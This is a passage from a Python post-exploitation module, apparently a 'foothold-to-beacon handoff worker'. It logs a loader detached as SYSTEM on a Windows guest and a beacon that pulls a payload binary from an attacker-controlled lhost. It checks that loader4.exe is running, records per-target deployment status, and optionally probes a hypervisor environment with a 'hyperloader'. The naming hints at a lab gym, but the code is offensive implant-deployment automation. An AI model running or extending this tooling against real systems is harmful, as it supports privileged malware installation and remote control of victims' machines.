    tlog(f"[handoff] loader detached as SYSTEM; beacon pulls /s/payload.bin from {lhost}:{http_port}")
    verify = winbox_gym.run_cli(["exec", "--timeout", "60", "tasklist"], timeout=120)
    running = _LOADER_NAME in str(verify.get("output") or "").lower()
    if running:
        tlog("[handoff] loader4.exe confirmed running on the guest (SYSTEM)")
        _mark_status(target, sessions_dir, "deployed")
    else:
        tlog("[handoff] loader not visible yet — check-in may still land (stage wrap + fetch take a moment)")
        _mark_status(target, sessions_dir, "pending")
    if _flag(payload, WINDOWS_LOADER_KNOB):
        tlog("[handoff] probing the WHvP isolated execution environment (loop_windows_hyperloader)")
        _run_hyperloader_probe(target, tlog)


def _mark_status(target: str, sessions_dir: Path, status: str, client_id: str = "") -> None:
    """Update the dedupe marker status (never raises).

    Args:
        target: Host address.
        sessions_dir: Sessions directory.
        status: One of ``pending``, ``deployed``, ``failed``.
        client_id: Beacon client id once known.
    """
    try:
        marker = _marker_path(target, sessions_dir)
        state = {}
        if marker.is_file():
            state = json.loads(marker.read_text(encoding="utf-8"))
        state.update({"status": status, "updated_at": datetime.now(UTC).isoformat()})
        if client_id:
            state["client_id"] = client_id
        marker.write_text(json.dumps(state, indent=2), encoding="utf-8")
    except (OSError, ValueError):
        pass


__all__ = [
    "HANDOFF_ENV",
    "HANDOFF_FLAG",
    "POST_FOOTHOLD_GOAL",
    "already_handed_off",
    "handoff_enabled",
    "maybe_beacon_handoff",
]


def _main() -> int:
    """Run the detached handoff worker (``python -m modules.lazy_handoff --worker``)."""
    parser = argparse.ArgumentParser(description="Foothold-to-beacon handoff worker")
    parser.add_argument("--worker", action="store_true")
    parser.add_argument("--target", required=True)
    parser.add_argument("--source", default="")
    parser.add_argument("--wait-s", type=float, default=DEFAULT_DEPLOY_WAIT_S)
    parser.add_argument("--rounds", type=int, default=DEFAULT_ROUNDS)
    parser.add_argument("--task-id", default="")
    args = parser.parse_args()
    _handoff_worker(
        args.target,
        args.source,
        log=print,
        sessions_dir=SESSIONS_DIR,
        wait_s=args.wait_s,
        rounds=args.rounds,
        task_id=args.task_id,
    )
    return 0


if __name__ == "__main__":
    raise SystemExit(_main())
